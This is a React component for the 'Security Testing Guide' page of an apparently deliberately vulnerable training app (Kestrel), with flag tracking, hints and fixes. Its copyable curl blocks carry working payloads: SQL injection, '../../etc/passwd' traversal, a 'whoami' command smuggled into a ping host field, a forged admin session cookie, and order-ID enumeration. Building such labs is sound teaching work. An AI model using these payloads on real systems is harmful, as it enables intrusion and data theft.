import { useState } from 'react';
import {
  ChevronDown,
  ChevronUp,
  Copy,
  Check,
  RotateCcw,
  ArrowUpRight,
  Terminal,
} from 'lucide-react';
import { LAB_CHALLENGES } from '../data/challenges';
import { AppSection } from '../types';

interface GuideViewProps {
  labEnabled: boolean;
  onToggleLab: (enabled: boolean) => void;
  capturedFlags: string[];
  onNavigate: (section: AppSection) => void;
  onResetSandbox: () => Promise<void>;
}

export function GuideView({
  labEnabled,
  onToggleLab,
  capturedFlags,
  onNavigate,
  onResetSandbox,
}: GuideViewProps) {
  const [revealedIds, setRevealedIds] = useState<Record<string, boolean>>({});
  const [copiedId, setCopiedId] = useState<string | null>(null);
  const [resetMessage, setResetMessage] = useState<string | null>(null);

  const toggleReveal = (id: string) => {
    setRevealedIds((prev) => ({ ...prev, [id]: !prev[id] }));
  };

  const handleCopy = (id: string, text: string) => {
    navigator.clipboard.writeText(text);
    setCopiedId(id);
    setTimeout(() => setCopiedId(null), 1500);
  };

  const handleReset = async () => {
    await onResetSandbox();
    setResetMessage('Sandbox state and captured progress have been reset.');
    setTimeout(() => setResetMessage(null), 3500);
  };

  return (
    <div className="space-y-10 max-w-4xl">
      <div className="border-b border-slate-200 pb-5 space-y-2">
        <h1 className="text-3xl font-bold text-slate-950 tracking-tight">
          Security Testing Guide
        </h1>
        <p className="text-sm text-slate-600 leading-relaxed max-w-2xl">
          Practical penetration testing workflow for evaluating Kestrel. To simulate a real
          black-box engagement without on-screen hints, disable the Security Lab overlay below
          and inspect traffic using browser DevTools, curl, or an intercepting proxy.
        </p>
      </div>

      {/* Lab Mode & Flag Controls */}
      <section className="bg-white border border-slate-200 rounded-xl p-6 space-y-5">
        <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-4">
          <div className="space-y-1">
            <h2 className="text-base font-semibold text-slate-950">
              Security Lab & Flag Overlay
            </h2>
            <p className="text-xs text-slate-500 max-w-xl">
              When disabled, the floating Security Lab drawer, HTTP inspector widget, and flag
              notifications are hidden across the entire site.
            </p>
          </div>

          <div className="flex items-center gap-3 shrink-0">
            <button
              type="button"
              role="switch"
              aria-checked={labEnabled}
              onClick={() => onToggleLab(!labEnabled)}
              className={`px-4 py-2 text-xs font-medium rounded-lg border transition-colors cursor-pointer whitespace-nowrap ${
                labEnabled
                  ? 'bg-blue-700 text-white border-blue-700 hover:bg-blue-800'
                  : 'bg-slate-100 text-slate-800 border-slate-300 hover:bg-slate-200'
              }`}
            >
              {labEnabled ? 'Security Lab: Enabled' : 'Security Lab: Disabled'}
            </button>

            <button
              type="button"
              onClick={handleReset}
              className="px-3.5 py-2 text-xs font-medium text-slate-700 bg-white border border-slate-300 hover:bg-slate-50 rounded-lg flex items-center gap-1.5 cursor-pointer whitespace-nowrap"
            >
              <RotateCcw className="w-3.5 h-3.5" />
              Reset Data
            </button>
          </div>
        </div>

        {resetMessage && (
          <p className="text-xs font-medium text-emerald-700">{resetMessage}</p>
        )}

        <div className="pt-3 border-t border-slate-100 flex flex-wrap items-center gap-6 text-xs text-slate-500">
          <span>
            Status:{' '}
            <strong className="text-slate-800">
              {labEnabled ? 'Lab helpers visible' : 'Clean black-box mode'}
            </strong>
          </span>
          <span aria-hidden="true">·</span>
          <span className="tabular-nums">
            Captured flags: <strong className="text-slate-800">{capturedFlags.length}</strong> /{' '}
            {LAB_CHALLENGES.length}
          </span>
          <span aria-hidden="true">·</span>
          <span>
            Demo account: <code className="font-mono text-slate-800">customer</code> /{' '}
            <code className="font-mono text-slate-800">kestrel2026</code>
          </span>
        </div>
      </section>

      {/* Methodology Overview */}
      <section className="space-y-4">
        <h2 className="text-lg font-semibold text-slate-950">Recommended Testing Workflow</h2>
        <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
          <div className="bg-white border border-slate-200 rounded-xl p-5 space-y-2">
            <p className="text-xs font-medium text-slate-500">01. Reconnaissance</p>
            <h3 className="text-sm font-semibold text-slate-900">
              Inspect Standard Crawler & Network Paths
            </h3>
            <p className="text-xs text-slate-600 leading-relaxed">
              Start by checking <code className="font-mono">/robots.txt</code>,{' '}
              <code className="font-mono">/.well-known/security.txt</code>, and browser DevTools
              Network requests while browsing Catalog and Support documents.
            </p>
          </div>

          <div className="bg-white border border-slate-200 rounded-xl p-5 space-y-2">
            <p className="text-xs font-medium text-slate-500">02. Authentication & Session</p>
            <h3 className="text-sm font-semibold text-slate-900">
              Audit Login Queries & Cookie Storage
            </h3>
            <p className="text-xs text-slate-600 leading-relaxed">
              Test how the login form handles special characters, then examine the{' '}
              <code className="font-mono">kestrel_session</code> cookie in Application Storage to
              see whether role claims are cryptographically signed.
            </p>
          </div>

          <div className="bg-white border border-slate-200 rounded-xl p-5 space-y-2">
            <p className="text-xs font-medium text-slate-500">03. Input Handling</p>
            <h3 className="text-sm font-semibold text-slate-900">
              Test Search, Reviews, Files & Diagnostics
            </h3>
            <p className="text-xs text-slate-600 leading-relaxed">
              Probe catalog search, product review forms, document retrieval parameters, and the
              network ping host field for injection or traversal behavior.
            </p>
          </div>

          <div className="bg-white border border-slate-200 rounded-xl p-5 space-y-2">
            <p className="text-xs font-medium text-slate-500">04. Access & Business Logic</p>
            <h3 className="text-sm font-semibold text-slate-900">
              Verify Object Ownership & Server Pricing
            </h3>
            <p className="text-xs text-slate-600 leading-relaxed">
              Check whether order lookup enforces user ownership across sequential IDs, and verify
              whether checkout recalculates totals strictly on the server.
            </p>
          </div>
        </div>
      </section>

      {/* Termux & Terminal CLI Guide */}
      <section className="space-y-4">
        <div className="flex items-center gap-2">
          <Terminal className="w-5 h-5 text-slate-800" />
          <div>
            <h2 className="text-lg font-semibold text-slate-950">Termux &amp; Terminal CLI Guide</h2>
            <p className="text-xs text-slate-500">
              Test HTTP endpoints directly from Android Termux, Linux, or macOS shells using curl and jq
            </p>
          </div>
        </div>

        <div className="space-y-4">
          {[
            {
              id: 'cli-setup',
              title: '01. Termux Package Setup & Target Variable',
              desc: 'Install curl and jq in Termux (skip pkg on desktop Linux/macOS), then export the target base URL.',
              cmd: `pkg update && pkg install -y curl jq\nexport TARGET="${typeof window !== 'undefined' ? window.location.origin : 'http://localhost:3000'}"`,
            },
            {
              id: 'cli-recon',
              title: '02. Reconnaissance & Crawler Files',
              desc: 'Inspect standard discovery routes and response headers without opening a browser.',
              cmd: `curl -s "$TARGET/robots.txt"\ncurl -i -s "$TARGET/.well-known/security.txt"`,
            },
            {
              id: 'cli-auth',
              title: '03. Login, Cookie Extraction & Base64 Inspection',
              desc: 'Authenticate into cookies.txt, extract the kestrel_session cookie, and decode its JSON payload.',
              cmd: `curl -s -c cookies.txt -X POST "$TARGET/api/auth/login" \\\n  -H "Content-Type: application/json" \\\n  -d '{"username":"customer","password":"kestrel2026"}' | jq .\n\ngrep kestrel_session cookies.txt | awk '{print $7}' | base64 -d`,
            },
            {
              id: 'cli-cookie-tamper',
              title: '04. Re-encode Session Token & Test Access Control',
              desc: 'Generate a modified Base64 token and pass it in the Cookie header to test server-side role verification.',
              cmd: `ADMIN_TOKEN=$(printf '{"id":102,"username":"customer","email":"andi.pratama@example.com","role":"admin","fullName":"Andi Pratama","department":"External Client"}' | base64 | tr -d '\\n')\ncurl -s "$TARGET/api/admin/users" -H "Cookie: kestrel_session=$ADMIN_TOKEN" | jq .`,
            },
            {
              id: 'cli-inputs',
              title: '05. Probing Parameters, Files & Diagnostics',
              desc: 'Test URL-encoded search parameters, sequential order IDs, document paths, and JSON POST bodies.',
              cmd: `# Search parameter & IDOR check\ncurl -sG "$TARGET/api/products" --data-urlencode "q=' OR 1=1" | jq .\ncurl -s "$TARGET/api/orders/1000" | jq .\n\n# File parameter & ping utility\ncurl -sG "$TARGET/api/files" --data-urlencode "name=../../etc/passwd" | jq .\ncurl -s -X POST "$TARGET/api/diagnostics/ping" \\\n  -H "Content-Type: application/json" \\\n  -d '{"host":"127.0.0.1; whoami"}' | jq .`,
            },
          ].map((block) => (
            <div
              key={block.id}
              className="bg-white border border-slate-200 rounded-xl p-5 space-y-3"
            >
              <div className="flex items-start justify-between gap-4">
                <div>
                  <h3 className="text-sm font-semibold text-slate-900">{block.title}</h3>
                  <p className="text-xs text-slate-600 mt-0.5">{block.desc}</p>
                </div>
                <button
                  type="button"
                  onClick={() => handleCopy(block.id, block.cmd)}
                  className="px-2.5 py-1.5 text-xs font-medium text-slate-700 bg-slate-100 hover:bg-slate-200 rounded-lg flex items-center gap-1 shrink-0 cursor-pointer"
                >
                  {copiedId === block.id ? (
                    <>
                      <Check className="w-3.5 h-3.5 text-emerald-700" />
                      Copied
                    </>
                  ) : (
                    <>
                      <Copy className="w-3.5 h-3.5" />
                      Copy
                    </>
                  )}
                </button>
              </div>
              <pre className="p-3.5 bg-slate-950 text-slate-100 rounded-lg font-mono text-xs overflow-x-auto leading-relaxed">
                {block.cmd}
              </pre>
            </div>
          ))}
        </div>
      </section>

      {/* Expandable Walkthrough Reference */}
      <section className="space-y-4">
        <div className="flex items-center justify-between">
          <div>
            <h2 className="text-lg font-semibold text-slate-950">Scenario Reference</h2>
            <p className="text-xs text-slate-500 mt-0.5">
              Expand any scenario only if you want hints, target endpoints, or sample payloads
            </p>
          </div>
        </div>

        <div className="divide-y divide-slate-200 bg-white border border-slate-200 rounded-xl overflow-hidden">
          {LAB_CHALLENGES.map((item) => {
            const isRevealed = Boolean(revealedIds[item.id]);
            const isCaptured = capturedFlags.includes(item.id);
            return (
              <div key={item.id} className="p-5 space-y-3">
                <div className="flex items-start justify-between gap-4">
                  <div className="space-y-1">
                    <div className="text-xs text-slate-500 flex flex-wrap items-center gap-2">
                      <span className="font-mono">{item.number}.</span>
                      <span>{item.category}</span>
                      <span aria-hidden="true">·</span>
                      <span>{item.difficulty}</span>
                      {labEnabled && (
                        <>
                          <span aria-hidden="true">·</span>
                          <span
                            className={
                              isCaptured ? 'text-emerald-700 font-semibold' : 'text-slate-500'
                            }
                          >
                            {isCaptured ? 'Solved' : 'Unsolved'}
                          </span>
                        </>
                      )}
                    </div>
                    <h3 className="text-sm font-semibold text-slate-950">{item.title}</h3>
                  </div>

                  <div className="flex items-center gap-2 shrink-0">
                    <button
                      type="button"
                      onClick={() => onNavigate(item.targetSection)}
                      className="px-2.5 py-1.5 text-xs font-medium text-blue-700 hover:bg-blue-50 rounded-lg flex items-center gap-1 cursor-pointer whitespace-nowrap"
                    >
                      Open Area
                      <ArrowUpRight className="w-3.5 h-3.5" />
                    </button>
                    <button
                      type="button"
                      onClick={() => toggleReveal(item.id)}
                      className="px-2.5 py-1.5 text-xs font-medium text-slate-700 bg-slate-100 hover:bg-slate-200 rounded-lg flex items-center gap-1 cursor-pointer whitespace-nowrap"
                    >
                      {isRevealed ? 'Hide Hint' : 'Show Hint'}
                      {isRevealed ? (
                        <ChevronUp className="w-3.5 h-3.5" />
                      ) : (
                        <ChevronDown className="w-3.5 h-3.5" />
                      )}
                    </button>
                  </div>
                </div>

                {isRevealed && (
                  <div className="p-4 bg-slate-50 border border-slate-200 rounded-lg space-y-2.5 text-xs">
                    <p className="text-slate-700">{item.summary}</p>
                    <p className="text-slate-600">
                      <strong className="text-slate-900">Target: </strong>
                      <code className="font-mono">{item.endpoint}</code>
                    </p>
                    <p className="text-slate-600">
                      <strong className="text-slate-900">Hint: </strong>
                      {item.hint}
                    </p>
                    <div className="flex items-center justify-between gap-2 bg-white border border-slate-200 rounded-lg p-2.5">
                      <code className="font-mono text-[11px] text-slate-900 break-all">
                        {item.sampleInput}
                      </code>
                      <button
                        type="button"
                        onClick={() => handleCopy(item.id, item.sampleInput)}
                        className="px-2 py-1 text-[11px] font-medium text-slate-700 bg-slate-100 hover:bg-slate-200 rounded flex items-center gap-1 shrink-0 cursor-pointer"
                      >
                        {copiedId === item.id ? (
                          <>
                            <Check className="w-3 h-3 text-emerald-700" />
                            Copied
                          </>
                        ) : (
                          <>
                            <Copy className="w-3 h-3" />
                            Copy
                          </>
                        )}
                      </button>
                    </div>
                    <p className="text-slate-600">
                      <strong className="text-slate-900">Fix: </strong>
                      {item.remediation}
                    </p>
                  </div>
                )}
              </div>
            );
          })}
        </div>
      </section>
    </div>
  );
}
